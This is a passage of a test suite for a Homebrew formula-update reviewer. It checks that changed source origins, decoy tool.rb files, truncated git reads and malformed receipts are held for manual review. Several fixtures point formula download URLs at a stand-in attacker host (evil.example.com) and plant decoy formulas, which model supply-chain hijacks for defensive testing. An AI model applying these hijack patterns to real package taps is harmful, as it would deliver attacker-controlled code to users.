    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v.reason).toBe("git could not read the formula diff (rc 129 (git 2.41 or newer is needed)) — manual review");
  });
  test("Me a formula file the tap moved to a subdirectory: the installed text is read from its old path, so the source repo is still checked", async () => {
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: "https://evil.example.com/tool/1.1/tool-1.1.tar.gz", artifact: "source", after: moved, rbPath: "Formula/t/tool.rb" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("source repo changed:");
  });
  test("Me a moved prebuilt formula from the same repo: its installed text is recovered, so it is reviewed (with none it would be held)", async () => {
    const v = await review({ after: moved, rbPath: "Formula/t/tool.rb" });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
  });
  // Where the installed file was, at the installed revision (`before` moves it there; the new formula is at Formula/tool.rb).
  const wasAt = (path: string) => (t: string) => {
    mkdirSync(join(t, path.split("/").slice(0, -1).join("/") || "."), { recursive: true });
    renameSync(join(t, "Formula/tool.rb"), join(t, path));
  };
  /** A tap whose formulas all lived in `dir` ("" for the tap root) at the installed revision, tool.rb at `dir`/`sub`. */
  const layout = (dir: string, sub = "") => (t: string) => {
    const to = (f: string) => join(t, dir, f === "tool.rb" ? sub : "", f);
    mkdirSync(join(t, dir, sub), { recursive: true });
    renameSync(join(t, "Formula/tool.rb"), to("tool.rb"));
    if (dir !== "Formula") renameSync(join(t, "Formula/helper.rb"), to("helper.rb"));
  };
  for (const [dir, sub] of [["HomebrewFormula", ""], ["HomebrewFormula", "t"], ["", ""], ["Formula", "t"]] as const) {
    test(`Me the installed formula was at ${[dir, sub, "tool.rb"].filter(Boolean).join("/")}, brew's formula directory then: found, a prebuilt from the same repo is reviewed`, async () => {
      expect(await review({ before: layout(dir, sub) })).toMatchObject({ rc: 0, calls: 1 });
    });
  }
  test("Me a tool.rb in HomebrewFormula/ while Formula/ existed (brew never read it): not counted, held", async () => {
    const v = await review({ before: wasAt("HomebrewFormula/tool.rb") });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("(no single tool.rb there)");
  });
  test("Me a decoy tool.rb in HomebrewFormula/ while Formula/ held the real one: the decoy counts nothing, the real one is compared", async () => {
    const decoy = (t: string) => {
      mkdirSync(join(t, "HomebrewFormula"), { recursive: true });
      writeFileSync(join(t, "HomebrewFormula/tool.rb"), rb("https://evil.example.com/tool/1.0/tool-1.0.tar.gz", "1.0"));
    };
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source", before: decoy, after: moved, rbPath: "Formula/t/tool.rb" });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
  });
  test("Me git show of the file found fails: held, with its own reason", async () => {
    const fx = fixture({ after: moved, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (args.includes("show") && args.includes(`${fx.oldRev}:Formula/tool.rb`) ? { rc: 128, out: "" } : fx.env.git(d, args)) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe(`cannot read the installed formula at its tap revision ${fx.oldRev.slice(0, 12)} (git show of Formula/tool.rb failed) — manual review`);
  });
  test("Me the installed formula was at cmd/tool.rb (not a formula directory): not found → FLAG", async () => {
    const v = await review({ before: wasAt("cmd/tool.rb") });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("cannot read the installed formula at its tap revision");
  });
  test("Me no file of that name at the installed revision (renamed to another name): FLAG", async () => {
    const v = await review({ before: wasAt("Formula/tool-old.rb") });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("cannot read the installed formula at its tap revision");
  });
  test("Me a decoy second tool.rb under a non-ASCII directory at the installed revision is listed (ls-tree -z): no single file, held", async () => {
    const decoy = (t: string) => {
      mkdirSync(join(t, "Formula/é"), { recursive: true });
      writeFileSync(join(t, "Formula/é/tool.rb"), rb("https://evil.example.com/tool/1.0/tool-1.0.tar.gz", "1.0"));
    };
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: "https://evil.example.com/tool/1.1/tool-1.1.tar.gz", artifact: "source", before: decoy, after: moved, rbPath: "Formula/t/tool.rb" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("(no single tool.rb there)");
  });
  test("Me a file only ending in the name (Formula/a/xtool.rb) is not the formula: none found, held", async () => {
    const v = await review({ before: wasAt("Formula/a/xtool.rb") });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("(no single tool.rb there)");
  });
  test("Me a real move from HomebrewFormula/ (the formula directory then) into Formula/: the deleted file is in a formula directory, reviewed", async () => {
    const back = (t: string) => void git(t, "rm", "-q", "HomebrewFormula/tool.rb");
    const v = await review({ before: layout("HomebrewFormula"), after: back });
    expect(v).toMatchObject({ rc: 0, calls: 1 });
    expect(git(v.fx.tap, "diff", "--name-status", "--no-renames", `${v.fx.oldRev}..${v.fx.head}`).out).toContain("D\tHomebrewFormula/tool.rb");
  });
  test("Me a real move of a root tool.rb into Formula/ while Formula/ existed (brew read Formula/, not the root): held", async () => {
    const back = (t: string) => void git(t, "rm", "-q", "tool.rb");
    const v = await review({ before: wasAt("tool.rb"), after: back });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toContain("(no single tool.rb there)");
  });
  test("Me a real move of a root-only tap's tool.rb into Formula/: found at the root, then the deleted root file is a tap support change (listed with --no-renames): held", async () => {
    const back = (t: string) => void git(t, "rm", "-q", "tool.rb");
    const v = await review({ before: layout(""), after: back });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("tap support files changed — manual review: ");
    expect(v.reason).toContain("tool.rb");
  });
  test("Me git cannot list the installed revision (ls-tree fails): FLAG", async () => {
    const fx = fixture({ after: moved, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (args.includes("ls-tree") ? { rc: 128, out: "" } : fx.env.git(d, args)) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toMatch(/^cannot list the tap at revision [0-9a-f]{12} — manual review$/);
  });
  test.each([
    ["the formula diff", (args: string[]) => args.includes("diff") && args.includes("--"), /^git could not read the formula diff \(rc 128\) — manual review$/],
    ["the changed-files list", (args: string[]) => args[0] === "diff" && args.includes("--name-only"), /^git could not list the changed tap files \(rc 128\) — manual review$/],
  ] as const)("Me git cannot read %s (an answer cut at its bound has rc 125 or another failure): FLAG, never an empty list", async (_what, fails, why) => {
    const fx = fixture({ after: moved, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (fails(args) ? { rc: 128, out: "" } : fx.env.git(d, args)) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toMatch(why);
  });
  test.each([
    ["the formula diff", (args: string[]) => args.includes("diff") && args.includes("--"), /^git could not read the formula diff/],
    ["the changed-files list", (args: string[]) => args[0] === "diff" && args.includes("--name-only"), /^git could not list the changed tap files/],
  ] as const)("Me a git read of %s that comes back cut (truncated, even with rc 0): FLAG, never a partial list", async (_what, cut, why) => {
    const fx = fixture({ after: moved, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (cut(args) ? { rc: 0, out: "partial", truncated: true } : fx.env.git(d, args)) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toMatch(why);
  });
  test.each([
    ["the first git show", (args: string[], oldRev: string) => args.includes("show") && args.includes(`${oldRev}:Formula/t/tool.rb`), /^cannot list the tap at revision [0-9a-f]{12} — manual review$/, true],
    ["the ls-tree listing", (args: string[]) => args.includes("ls-tree"), /^cannot list the tap at revision [0-9a-f]{12} — manual review$/, false],
    ["the git show of the file found", (args: string[], oldRev: string) => args.includes("show") && args.includes(`${oldRev}:Formula/tool.rb`), /\(git show of Formula\/tool\.rb failed\) — manual review$/, false],
  ] as const)("Me %s comes back cut (truncated, rc 0): FLAG, never read as the installed text", async (_what, cut, why, listFails) => {
    const fx = fixture({ after: moved, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = {
      ...fx.env,
      git: async (d, args) => (args.includes("ls-tree") && listFails ? { rc: 128, out: "" } : cut(args, fx.oldRev) ? { rc: 0, out: "partial", truncated: true } : fx.env.git(d, args)),
    };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toMatch(why);
  });
  test("Me the receipt revision check that comes back cut (rc 0, truncated) is not 'present': noted as not in the clone, a whole-file review", async () => {
    const fx = fixture({ after: moved, rbPath: "Formula/t/tool.rb" });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, git: async (d, args) => (args[0] === "cat-file" ? { rc: 0, out: "", truncated: true } : fx.env.git(d, args)) };
    const v = await formulaReview(env, r, { pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head, newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {} });
    expect(JSON.stringify(v)).toContain("is not in the local tap clone");
  });
  test("Me the receipt revision exists but holds no single file of that name (two, here) → FLAG, no reviewer call, counted toward stuck", async () => {
    // At the old revision Formula/tool.rb and Formula/a/tool.rb both exist; brew now reads Formula/t/tool.rb.
    const twin = (t: string) => {
      mkdirSync(join(t, "Formula/a"), { recursive: true });
      writeFileSync(join(t, "Formula/a/tool.rb"), readFileSync(join(t, "Formula/tool.rb"), "utf8"));
    };
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: "https://evil.example.com/tool/1.1/tool-1.1.tar.gz", artifact: "source", before: twin, after: moved, rbPath: "Formula/t/tool.rb" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("cannot read the installed formula at its tap revision");
    // Counted toward stuck: no installed text was read.
    expect(v.unreadable).toBeUndefined();
  });
  test("Mf brew info gives no stable url: the new formula's own urls are compared, so a changed source repo is caught", async () => {
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: "https://evil.example.com/tool/1.1/tool-1.1.tar.gz", artifact: "source" }, [], APPROVE, { newUrl: "" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("source repo changed:");
  });
  test("Mf no stable url and none readable in the new formula → FLAG, no reviewer call, counted toward stuck", async () => {
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: "raw:url url_for_release", artifact: "source" }, [], APPROVE, { newUrl: "" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe("cannot read the new formula's url — manual review");
    expect(v.unreadable).toBeUndefined();
  });
  test("Mf no stable url, an allowed on_arm url then a changed-origin on_intel url in the new formula: every url is compared, held", async () => {
    const intel = `  on_intel do\n    url "https://evil.example.com/tool/1.1/tool-1.1.tar.gz"\n  end`;
    const v = await review({ oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1"), newExtra: `  on_arm do\n    url "${SOURCE("1.1")}"\n  end\n${intel}`, artifact: "source" }, [], APPROVE, { newUrl: "" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("source repo changed:");
    expect(v.reason).toContain("evil.example.com");
  });
  test("Md no stable url and an installed url that cannot be read: held (before, with no stable url it went to the reviewer)", async () => {
    const v = await review({ oldUrl: "const:" + SOURCE("1.0"), newUrl: SOURCE("1.1"), artifact: "source" }, [], APPROVE, { newUrl: "" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe("cannot read the installed formula's url — manual review");
    expect(v.unreadable).toBe(true);
  });
  test("Mg prebuilt whose installed formula exists but its url cannot be read: says so, not 'no installed formula revision'", async () => {
    const v = await review({ oldUrl: "raw:url url_for_release" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toBe("cannot read the installed formula's url — manual review");
    expect(v.unreadable).toBe(true);
  });
  test("Mg prebuilt with no receipt revision names that reason", async () => {
    expect((await review({ receipt: "none" })).reason).toBe("cannot establish the installed artifact kind (the install receipt for 1.0 records no tap revision) — manual review");
  });
  test("Mb an old formula with a source url in an on_arm block → source→prebuilt FLAG", async () => {
    const v = await review({ oldExtra: `  on_arm do\n    url "${SOURCE("1.0")}"\n  end` });
    expect(v.reason).toStartWith("artifact kind changed source→prebuilt");
  });
  test("Mb a source url inside a resource block does not count", async () => {
    const extra = `  resource "extra" do\n    url "${SOURCE("1.0")}"\n  end`;
    expect((await review({ oldExtra: extra, newExtra: extra })).rc).toBe(0);
  });
  test("D the url owner changed → FLAG, source repo changed", async () => {
    const v = await review({ newUrl: "https://github.com/examp1e/tool/releases/download/v1.1/tool-darwin-arm64.tar.gz" });
    expect(v).toMatchObject({ rc: 1, calls: 0 });
    expect(v.reason).toStartWith("source repo changed:");
  });
  test("D a non-GitHub url: host and first path segment are compared", async () => {
    const old = "https://releases.example.com/tool/1.0/tool_darwin_arm64.zip";
    expect((await review({ oldUrl: old, newUrl: "https://evil.example.com/tool/1.1/tool_darwin_arm64.zip" })).reason).toStartWith("source repo changed:");
    expect((await review({ oldUrl: old, newUrl: "https://releases.example.com/tool/1.1/tool_darwin_arm64.zip" })).rc).toBe(0);
  });
  test("Md the pin is the HEAD passed in at the start of the review, even if the tap moves during it", async () => {
    const fx = fixture();
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = {
      ...fx.env,
      brewInfo: async (name) => {
        writeFileSync(join(fx.tap, "Formula/helper.rb"), "class Helper < Formula\nend\n# moved\n");
        mustGit(GIT_TIMEOUT_MS, fx.tap, "commit", "-qam", "moved");
        return fx.env.brewInfo(name);
      },
    };
    const res = await formulaReview(env, r, {
      pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head,
      newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {},
    });
    expect(res.pin?.head).toBe(fx.head);
    expect(mustGit(GIT_TIMEOUT_MS, fx.tap, "rev-parse", "HEAD").out.trim()).not.toBe(fx.head);
  });
  for (const [label, text] of [
    ["null", "null"],
    ["an array", "[1]"],
    ["runtime_dependencies an object", `{"runtime_dependencies":{}}`],
    ["runtime_dependencies with a null entry", `{"runtime_dependencies":[null]}`],
    ["source not an object", `{"source":"x"}`],
  ] as const) {
    test(`a receipt of an odd shape (${label}) reads as no revision, never a crash`, async () => {
      const fx = fixture({ artifact: "source", oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1") });
      writeFileSync(join(fx.tap, "..", "Cellar/tool/1.0/INSTALL_RECEIPT.json"), text);
      const { r, prompts } = scripted([], APPROVE);
      const res = await formulaReview(fx.env, r, {
        pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "source", tapDir: fx.tap, head: fx.head,
        newUrl: SOURCE("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {},
      });
      expect(res.rc).toBe(0);
      expect(prompts[0]).toContain("no tap revision");
    });
  }
  test("a nested-array uses_from_macos entry is unresolved text, not the name inside it", async () => {
    const fx = fixture({ oldExtra: `  uses_from_macos "zlib"`, newExtra: `  uses_from_macos "zlib"` });
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, brewInfo: async (name) => (name === `${TAP}/tool` ? { ruby_source_path: "Formula/tool.rb", uses_from_macos: [["zlib"] as unknown as string] } : OTHER[name]) };
    const res = await formulaReview(env, r, {
      pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head,
      newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {},
    });
    expect(res).toMatchObject({ rc: 1, calls: 0 });
    expect(res.reason).toContain('["zlib"](unresolved)');
  });
  test("a uses_from_macos entry that is neither a name nor an object is an unresolved dependency", async () => {
    const fx = fixture();
    const { r } = scripted([], APPROVE);
    const env: FormulaEnv = { ...fx.env, brewInfo: async (name) => (name === `${TAP}/tool` ? { ruby_source_path: "Formula/tool.rb", uses_from_macos: [null as unknown as string] } : OTHER[name]) };
    const res = await formulaReview(env, r, {
      pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "prebuilt", tapDir: fx.tap, head: fx.head,
      newUrl: PREBUILT("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {},
    });
    expect(res).toMatchObject({ rc: 1, calls: 0, reason: "new dependency outside the official taps: null(unresolved) — manual review" });
  });
  test("an unreadable receipt is treated as no tap revision", async () => {
    const fx = fixture({ artifact: "source", oldUrl: SOURCE("1.0"), newUrl: SOURCE("1.1") });
    writeFileSync(join(fx.tap, "..", "Cellar/tool/1.0/INSTALL_RECEIPT.json"), "{not json");
    const { r, prompts } = scripted([], APPROVE);
    const res = await formulaReview(fx.env, r, {
      pkg: "tool", tap: TAP, oldVer: "1.0", newVer: "1.1", artifact: "source", tapDir: fx.tap, head: fx.head,
      newUrl: SOURCE("1.1"), officialTaps: OFFICIAL, host: "fixture", notify: () => {},
    });
    expect(res.rc).toBe(0);
    expect(prompts[0]).toContain("no tap revision");
  });
});

describe("formula prompts", () => {
  test("never use the word block (it reads as a contradiction in an approval)", async () => {
    const v = await review();
    const head = v.prompts[0]!.split("\nChunk 1 of")[0]!;
    for (const text of [head, FORMULA_TAIL.replace(VERDICT_CONTRACT, ""), SURFACE_TAIL.replace(VERDICT_CONTRACT, "")]) expect(text).not.toMatch(/\bblocks?\b/i);
  });
});
